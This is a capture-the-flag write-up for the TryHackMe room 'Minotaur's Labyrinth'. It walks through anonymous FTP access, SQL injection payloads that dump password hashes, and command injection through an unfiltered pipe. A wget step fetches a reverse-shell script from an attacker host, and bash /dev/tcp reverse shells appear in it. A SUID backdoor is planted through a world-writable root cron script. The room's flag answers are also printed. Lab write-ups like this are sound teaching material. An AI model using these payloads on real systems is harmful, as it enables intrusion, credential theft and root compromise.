---
tags:
  - CTF
  - TryHackMe
  - writeup
  - command-injection
  - cronjob
  - ftp
  - mariadb
  - php
  - privesc
  - sqli
  - web
  - cronjob-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Minotaur's Labyrinth — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** FTP / SQLi / Command Injection / Cronjob Privesc
- **Link:** https://tryhackme.com/r/room/labyrinth8llv

---

## Summary

Four-flag room with FTP anonymous access, a PHP web app with SQL injection and command injection, and a root cronjob writing to a world-writable script. Flag 1 is in a hidden FTP directory. Flag 2 requires cracking the admin (M!n0taur) MD5 hash from a SQLi dump and logging into the "User Pannel." The foothold comes from command injection on `/echo.php`, which has a character blacklist that doesn't filter the pipe (`|`) character. The blacklist blocks most reverse shell syntax, so the workaround is to wget a shell script and execute it. Privesc to root abuses a cronjob that runs `/timers/timer.sh` as root every minute, and the script is world-writable.

---

## Flags

| Question | Answer |
|----------|--------|
| Flag 1 (FTP) | `fl4g{tHa75_TH3_$7Ar7_ftPFLA9}` |
| Flag 2 (Database/Admin Panel) | `fla6{7H@Ts_tHe_Dat48as3_F149}` |
| User Flag | `fla9{5upeR_secr37_uSEr_flaG}` |
| Root Flag | `fL4G{YoU_R0OT3d_1T_coN9ra7$}` |

---

## Enumeration

### Port Scan

```
21/tcp    open  ftp       ProFTPD (anonymous login allowed)
80/tcp    open  http      Apache httpd 2.4.48 (Unix) OpenSSL/1.1.1k PHP/8.0.7
443/tcp   open  ssl/http  Apache httpd 2.4.48 (same app as port 80)
3306/tcp  open  mysql     MariaDB (remote connections blocked)
```

### FTP -- Anonymous Access

```bash
ftp <TARGET_IP>
# Login: anonymous (no password)
```

Contents:
```
/pub/message.txt       — hints at usernames: Daedalus, Minotaur
/pub/.secret/flag.txt  — Flag 1
/pub/.secret/keep_in_mind.txt — "he likes to keep things on a timer... literally"
```

> [!note] Hidden Directories
> Always `ls -la` on FTP. The `.secret` directory is invisible without the `-a` flag. The timer hint foreshadows the root privesc vector.

### Web App Surface

All routes redirect to `login.html` via 302, but curl doesn't follow redirects, so unauthenticated access to page content is possible.

```
/login.html    — login page with "Forgot Password?" (troll) and "Click here for root flag" (jebait.html, also troll)
/login.php     — POST authentication endpoint
/echo.php      — "echo" input to page (command injection target)
/api/          — API endpoints for People/Creatures search
/logs/         — exposed log directory
/js/login.js   — contains "obfuscated" credentials in an array
/phpmyadmin    — 403 forbidden
/session.php   — session management
/logout.php    — logout
```

### Credential Disclosure -- Log File

```bash
curl http://<TARGET_IP>/logs/post/post_log.log
```

Reveals a test POST request with plaintext credentials:
```
email=Daedalus&password=g2e55kh4ck5r
```

These same credentials are also in `/js/login.js`. Either path gets you authenticated.

### Authenticated Page -- User Pannel

After logging in as Daedalus, the main page has a search interface with a dropdown for "People" or "Creatures" tables. Source code contains a comment:

```html
<!-- Minotaur!!! Told you not to keep permissions in the same shelf as all the others
especially if the permission is equal to admin -->
```

This hints that admin-level users exist in the People table and the `permission` field matters.

---

## Flag 1 -- FTP

Located at `/pub/.secret/flag.txt` on the FTP server:

```
fl4g{tHa75_TH3_$7Ar7_ftPFLA9}
```

---

## Flag 2 -- SQL Injection on Search + Admin Login

### SQLi Discovery

The search field on the User Pannel queries `/api/people/search` (or `/api/creatures/search`). A single quote causes a 500 error, confirming injection:

```bash
curl http://<TARGET_IP>/api/people/search \
  -d "namePeople='" \
  -H "Cookie: PHPSESSID=<SESSION>" -v
# HTTP/1.0 500 Internal Server Error
```

### Dumping the People Table

```bash
curl http://<TARGET_IP>/api/people/search \
  -d "namePeople=' OR '1'='1" \
  -H "Cookie: PHPSESSID=<SESSION>"
```

Returns all rows with MD5 password hashes:

| User | Hash | Permission |
|------|------|------------|
| Eurycliedes | `42354020b68c7ed28dcdeabd5a2baf8e` | — |
| Menekrates | `0b3bebe266a81fbfaa79db1604c4e67f` | — |
| Philostratos | `b83f966a6f5a9cff9c6e1c52b0aa635b` | — |
| Daedalus | `b8e4c23686a3a12476ad7779e35f5eb6` | — |
| M!n0taur | `1765db9457f496a39859209ee81fbda4` | admin |

### UNION Injection for Full Extraction

```sql
' UNION SELECT 1,2,group_concat(namePeople,':',passwordPeople,':',permissionPeople SEPARATOR '<br>') FROM people;--
```

### Cracking M!n0taur's Hash

The M!n0taur MD5 hash cracks via online rainbow tables (CrackStation, Hashes.com, etc.). Use the cracked password to log in as `M!n0taur`.

After admin login, Flag 2 appears in the navbar. The admin panel also reveals a "Secret Stuff" link pointing to `/echo.php`.

> [!note] sqlmap Alternative
> The injectable field can also be passed to sqlmap for automated extraction. `--os-shell` fails due to write permissions on the web root, but full database dumping and file reads work.

---

## Exploitation -- Command Injection on echo.php

### Unauthenticated Access

`/echo.php` returns a 302 redirect to `login.html`, but the response body still contains the page content. Since curl doesn't follow redirects by default, authentication is **not required** to interact with the endpoint:

```bash
curl http://<TARGET_IP>/echo.php?search=test
# <div>test</div>
```

### Character Blacklist Discovery

The app filters most shell metacharacters:

```bash
curl "http://<TARGET_IP>/echo.php?search=test\;id"
# "You really think this is gonna be possible i fixed this @Deadalus -_- !!!?"
```

Blocked characters include: `;`, `$`, `` ` ``, `&`, `=`, and others. However, the **pipe character** (`|`) is not filtered:

```bash
curl "http://<TARGET_IP>/echo.php?search=test\|id"
# <div>uid=1(daemon) gid=1(daemon) groups=1(daemon)</div>
```

### Reverse Shell

The character blacklist makes inline reverse shell syntax difficult (blocks `&`, `>`, etc.). Workaround: host a bash reverse shell script and download it via wget.

**On attacker -- create `rs.sh`:**
```bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

**Download to target:**
```bash
curl "http://<TARGET_IP>/echo.php?search=\|wget+<ATTACKER_IP>/rs.sh+-O+/tmp/rs.sh"
```

**Start listener and execute:**
```bash
# Attacker
nc -lnvp 4444

# Trigger
curl "http://<TARGET_IP>/echo.php?search=\|bash+/tmp/rs.sh"
```

```
daemon@labyrinth:/opt/lampp/htdocs$ id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

> [!tip] Base64 Alternative
> Some writeups encode the reverse shell in base64 and pipe through `echo <B64> | base64 -d | bash`. This works but requires removing trailing `=` signs since they're filtered. The wget approach is cleaner.

### User Flag

```bash
cat /home/user/user.txt
# fla9{5upeR_secr37_uSEr_flaG}
```

---

## Privilege Escalation -- World-Writable Cronjob Script

### Discovery

Two non-standard directories exist at the filesystem root:

```bash
ls /
# ... reminders  timers ...

ls -la /timers/
# -rwxrwxrwx 1 root root 70 Jun 15  2021 timer.sh

ls -l /reminders/
# -rw-r--r-- 1 root root 32850 <recent_timestamp> dontforget.txt
```

`/timers/timer.sh` is **world-writable** and owned by root. It writes to `/reminders/dontforget.txt`, which updates every minute, confirming a root cronjob executes the script.

### Exploitation

Append a SUID backdoor command to the script:

```bash
echo "cp /bin/bash /tmp/backdoor && chmod u+s /tmp/backdoor" >> /timers/timer.sh
```

Wait ~60 seconds for the cronjob to fire, then:

```bash
/tmp/backdoor -p
whoami
# root
```

### Root Flag

```bash
cat /root/root.txt
# fL4G{YoU_R0OT3d_1T_coN9ra7$}
```

> [!tip] Alternative Privesc Payload
> Instead of a SUID backdoor, you can append a reverse shell directly to `timer.sh`:
> `echo "bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1" >> /timers/timer.sh`
> This gives a root shell on the next cron tick without needing the SUID intermediate step.

---

## Post-Exploitation Notes

### Database Credentials

After getting a shell as daemon, database credentials can be found in the web app configuration files under `/opt/lampp/htdocs/`. These provide local MariaDB root access, though this isn't needed for flags.

### User Enumeration

```bash
cat /etc/passwd | grep -v nologin | grep -v false
# root, daemon, minotaur
```

Only one non-system user (minotaur). Password reuse from the web app credentials does not work for `su minotaur`.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| MariaDB remote connection (port 3306) | Remote hosts explicitly blocked |
| jebait.html "root flag" link | Troll page, just credits the room creators |
| "Forgot Password?" link on login | Another troll, no functionality |
| sqlmap `--os-shell` | Write permissions denied on web root |
| `su minotaur` with web app password | Password reuse doesn't work |
| Inline reverse shell via command injection | Character blacklist blocks `&`, `>`, `;`, `$`, `` ` ``, `=` |
| SUID binary search | No exploitable SUID binaries on this box |
| `sudo -l` as daemon | No password, can't check |

---

## Bad Habits This Room Catches

> [!danger] **`ls -la` on FTP — Always Check for Hidden Directories**
> Flag 1 is in `/pub/.secret/flag.txt`. A bare `ls` or `dir` in FTP won't show it. The `.secret` directory also contains the timer hint that foreshadows the root privesc. This is the single most common missed step in FTP enumeration — hidden directories are invisible without `-a`. Make `ls -la` your default in every FTP session, every directory.

> [!danger] **`ls -la /` — Check for Non-Standard Directories at Filesystem Root**
> The privesc path starts at `/timers/timer.sh`, a world-writable script in a non-standard root directory. If you only check the usual locations (`/home`, `/tmp`, `/etc/cron*`), you miss it entirely. After every shell, run `ls -la /` and investigate anything that doesn't belong in the standard Linux filesystem hierarchy. `/proct`, `/timers`, `/reminders`, `/scripts` — these are all creator-planted.

> [!danger] **Test Character Blacklists Methodically — Don't Give Up After One Filter**
> The command injection on `/echo.php` blocks `;`, `$`, backticks, `&`, and `=`. Most beginners try `; id`, see "blocked," and assume command injection isn't possible. But the pipe (`|`) character isn't filtered. Testing each metacharacter individually (`;`, `|`, `&`, `&&`, `||`, backticks, `$()`) only takes a minute and finds the gap in the blacklist.

---

## Don't Walk Into This

> [!warning] **Falling for Troll Links on the Login Page**
> The login page has a "Forgot Password?" link and a "Click here for root flag" link (to `jebait.html`). Both are deliberate trolls. The instinct is to explore every link. But if a CTF room hands you the "root flag" on the login page with no exploitation, it's bait. Spend your time on the search form (SQLi) and command injection endpoint instead.

> [!warning] **Assuming a 302 Redirect Means Authentication Is Required**
> `/echo.php` returns a 302 redirect to `login.html`, but the response body contains the full page content and *processes your input*. Curl doesn't follow redirects by default, so the endpoint is fully exploitable without logging in. The instinct is "redirected to login = need creds." Always check what the response body contains before assuming auth is enforced.

---

## Key Lessons

> [!tip] Curl Doesn't Follow Redirects
> A 302 redirect to `login.html` doesn't mean the endpoint is inaccessible. Curl returns the response body before redirecting, so `/echo.php` was exploitable without authentication. Always check with curl before assuming auth is required.

> [!tip] Enumerate Character Blacklists Methodically
> When command injection is filtered, test each metacharacter individually: `;`, `|`, `&`, `&&`, `||`, `` ` ``, `$()`, `\n`. One miss in the blacklist is all you need. Here, pipe (`|`) was the gap.

> [!tip] World-Writable Scripts in Root-Owned Directories
> Any script that root executes on a schedule and that non-privileged users can write to is an instant privesc. Check `/timers`, `/opt`, `/scripts`, and similar non-standard directories alongside the usual cronjob locations.

> [!tip] FTP Hidden Directories
> Always use `ls -la` on FTP servers. `.secret`, `.hidden`, `.backup` directories are common CTF patterns but also reflect real-world misconfigurations.

> [!tip] Source Code Comments
> HTML comments in this room revealed the admin username convention (`M!n0taur`), hinted at the permission structure, and confirmed the search field was worth investigating for injection.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `rustscan`, `gobuster`
- `ftp` (anonymous login)
- `curl`
- `sqlmap` (optional, for automated database extraction)
- CrackStation / Hashes.com (MD5 cracking)
- `nc` (reverse shell listener)

---

## Tags

#ctf #thm #tryhackme #sqli #command-injection #ftp #cronjob #privesc #web #php #mariadb

---

*TryHackMe — Minotaur's Labyrinth | Pwned*
